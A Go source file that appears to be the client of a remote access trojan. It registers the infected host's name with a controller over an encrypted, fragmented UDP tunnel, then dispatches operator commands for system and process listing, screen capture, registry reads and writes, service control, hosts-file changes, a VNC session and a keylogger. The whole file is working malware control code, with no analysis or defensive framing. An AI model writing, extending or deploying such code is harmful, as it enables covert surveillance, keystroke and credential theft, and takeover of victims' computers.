package main

import (
	"encoding/base64"
	"log"
	"math/rand"
	"net"
	"strconv"
	"sync"
	"time"

	"rhkwp/protocol"
)

type client struct {
	conn   *net.UDPConn
	host   net.IP
	cipher *protocol.Cipher
	sid    uint16
	seq    uint16
	defrag *protocol.Defrag
	mu     sync.Mutex
}

func txid() uint16 { return uint16(rand.Int()) }

func (c *client) send(ciph *protocol.Cipher, m *protocol.Msg) error {
	plain, err := m.Encode()
	if err != nil {
		return err
	}
	ct, err := ciph.Seal(plain)
	if err != nil {
		return err
	}
	c.mu.Lock()
	defer c.mu.Unlock()
	for _, o := range protocol.FragOffsets(len(ct)) {
		h := protocol.TunHdr{Sid: c.sid, Seq: c.seq, Idx: o.Idx, Tot: o.Tot}
		c.seq++
		if _, err := c.conn.Write(protocol.FragBuild(txid(), false, h, ct[o.Start:o.Start+o.Len])); err != nil {
			return err
		}
	}
	return nil
}

// hello: 기본키로 reg 전송 → 서버가 발급한 세션키 수신
func (c *client) hello() error {
	base, err := protocol.BaseKey()
	if err != nil {
		return err
	}
	plain, err := (&protocol.Msg{T: protocol.TReg, Host: hostname()}).Encode()
	if err != nil {
		return err
	}
	ct, err := base.Seal(plain)
	if err != nil {
		return err
	}
	for _, o := range protocol.FragOffsets(len(ct)) {
		h := protocol.TunHdr{Sid: 0, Idx: o.Idx, Tot: o.Tot}
		if _, err := c.conn.Write(protocol.FragBuild(txid(), false, h, ct[o.Start:o.Start+o.Len])); err != nil {
			return err
		}
	}
	pkt := make([]byte, 4096)
	if err := c.conn.SetReadDeadline(time.Now().Add(5 * time.Second)); err != nil {
		return err
	}
	for {
		n, _, err := c.conn.ReadFromUDP(pkt)
		if err != nil {
			return err
		}
		h, frag, err := protocol.FragParse(pkt[:n])
		if err != nil || h.Sid != 0 {
			continue
		}
		raw, ok := c.defrag.Feed(h, frag)
		if !ok {
			continue
		}
		dec, err := base.Open(raw)
		if err != nil {
			continue
		}
		m := &protocol.Msg{}
		if err := m.Decode(dec); err != nil || m.T != protocol.TSKey {
			continue
		}
		sid, err := strconv.ParseUint(m.SID, 16, 16)
		if err != nil {
			return err
		}
		key, err := base64.StdEncoding.DecodeString(m.K)
		if err != nil {
			return err
		}
		if c.cipher, err = protocol.NewCipher(key); err != nil {
			return err
		}
		c.sid = uint16(sid)
		return c.conn.SetReadDeadline(time.Time{})
	}
}

func (c *client) loop() error {
	pkt := make([]byte, 4096)
	for {
		n, _, err := c.conn.ReadFromUDP(pkt)
		if err != nil {
			return err
		}
		h, frag, err := protocol.FragParse(pkt[:n])
		if err != nil || h.Sid != c.sid {
			continue
		}
		raw, ok := c.defrag.Feed(h, frag)
		if !ok {
			continue
		}
		dec, err := c.cipher.Open(raw)
		if err != nil {
			continue
		}
		m := &protocol.Msg{}
		if err := m.Decode(dec); err != nil {
			continue
		}
		switch m.T {
		case protocol.TReq:
			go c.dispatch(m)
		case protocol.TInp:
			handleInput(m)
		}
	}
}

func (c *client) dispatch(m *protocol.Msg) {
	ok, data := c.handle(m)
	res := m.Res(m.ID, ok, data)
	res.SID = sessionHex(c.sid)
	if err := c.send(c.cipher, res); err != nil {
		log.Printf("res %s: %v", m.Cmd(), err)
	}
}

func sessionHex(sid uint16) string {
	const hexd = "0123456789abcdef"
	return string([]byte{hexd[sid>>12&0xf], hexd[sid>>8&0xf], hexd[sid>>4&0xf], hexd[sid&0xf]})
}

func (c *client) handle(m *protocol.Msg) (bool, any) {
	switch m.Cmd() {
	case protocol.CmdSysinfo:
		return cmdSysinfo(m.Args())
	case protocol.CmdProcs:
		return cmdProcs(m.Args())
	case protocol.CmdCapture:
		go c.shoot()
		return true, nil
	case protocol.CmdWall:
		return cmdWall(m.Args())
	case protocol.CmdHost:
		return cmdHost(m.Args())
	case protocol.CmdRegRead:
		return cmdRegRead(m.Args())
	case protocol.CmdRegWrite:
		return cmdRegWrite(m.Args())
	case protocol.CmdSvcs:
		return cmdSvcs(m.Args())
	case protocol.CmdSvcCtl:
		return cmdSvcCtl(m.Args())
	case protocol.CmdVNC:
		go c.serveVNC()
		return true, nil
	case protocol.CmdKeylog:
		return c.keylog(m.Args())
	}
	return false, map[string]string{"err": "unknown command"}
}
